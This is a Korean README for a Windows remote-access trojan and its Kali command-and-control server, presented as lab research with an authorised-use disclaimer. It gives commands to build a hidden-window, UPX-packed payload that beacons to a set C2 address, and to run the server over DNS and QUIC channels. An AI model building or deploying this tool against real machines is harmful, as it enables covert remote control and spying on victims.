# Windows C2-RAT

Windows 실험용 payload와 Linux/Kali 제어 서버로 구성된 원격 관리 연구 프로젝트입니다. 네트워크 프로토콜, 화면 스트리밍, 원격 입력, Windows 시스템 제어를 격리된 테스트 환경에서 검증하는 것을 목적으로 합니다.

> **주의:** 이 프로젝트는 본인이 소유하거나 명시적인 허가를 받은 격리된 실험 환경에서만 사용하세요. 제3자의 시스템, 네트워크 또는 데이터에 접근하거나 지속성을 확보하는 용도로 사용하지 마세요.

## 구성

| 경로 | 설명 |
| --- | --- |
| `payload/` | Windows AMD64 클라이언트 payload |
| `server/` | Linux/Kali 제어 서버와 웹 UI |
| `protocol/` | 암호화 및 DNS 터널 프로토콜 |
| `server/web/` | 서버에 포함되는 웹 UI 및 noVNC 자산 |
| `dist/` | 빌드 결과물 |
| `Makefile` | 빌드와 테스트 명령 |

## 주요 기능

- 호스트, 사용자, 운영체제, IP, 프로세스 정보 조회
- 요청 기반 화면 캡처 및 브라우저 스트리밍
- 키보드·마우스 입력 전송
- 실험용 Windows 설정 제어
- UDP DNS 채널과 QUIC 채널을 통한 세션 통신
- 세션별 AES-GCM 암호화

## 요구사항

- Go `1.26.3` 이상
- Linux/Kali 빌드 환경
- Windows AMD64 테스트 VM
- payload 압축이 필요한 경우 `upx`

의존성은 `go.mod`에서 관리합니다.

## 빌드

기본 payload 서버 주소는 `192.168.204.128`입니다. 다른 주소를 사용하려면 `SERVER`를 지정하세요.

```bash
# payload와 서버 모두 빌드
make SERVER=192.168.204.128

# 개별 빌드
make SERVER=192.168.204.128 payload
make server
```

빌드 결과:

- `dist/test.exe`: Windows AMD64 payload
- `dist/c2server`: Linux AMD64 서버

`payload` 빌드는 `upx`를 사용해 `dist/test.exe`를 압축합니다. `upx`가 설치되어 있지 않으면 개별 Go 명령으로 압축 단계를 제외해 빌드할 수 있습니다.

```bash
mkdir -p dist
GOOS=windows GOARCH=amd64 go build -trimpath \
  -ldflags "-s -w -H windowsgui -X main.defaultServer=192.168.204.128" \
  -o dist/test.exe ./payload
```

## 실행

서버에서 다음과 같이 실행합니다.

```bash
./dist/c2server -udp 53 -quic :443 -http 8080
```

옵션:

| 옵션 | 기본값 | 설명 |
| --- | --- | --- |
| `-udp` | `53` | DNS/UDP 수신 포트 |
| `-quic` | `:443` | QUIC 수신 주소 |
| `-http` | `8080` | 웹 UI 포트 |

웹 UI는 서버의 `http://<server-address>:8080`에서 확인합니다.

payload 주소를 실행 시 지정할 수도 있습니다.

```text
test.exe -server 192.168.204.128
```

서버는 UDP/53과 UDP/443을 사용하므로, 실험 환경의 방화벽과 VM 네트워크 설정에서 해당 포트를 허용해야 합니다.

## 테스트

```bash
make test
```

테스트 명령은 protocol/server 패키지의 정적 검사와 테스트, Windows payload의 정적 검사를 수행합니다.

## 정리

```bash
make clean
```

`dist/` 아래의 빌드 결과물을 삭제합니다.
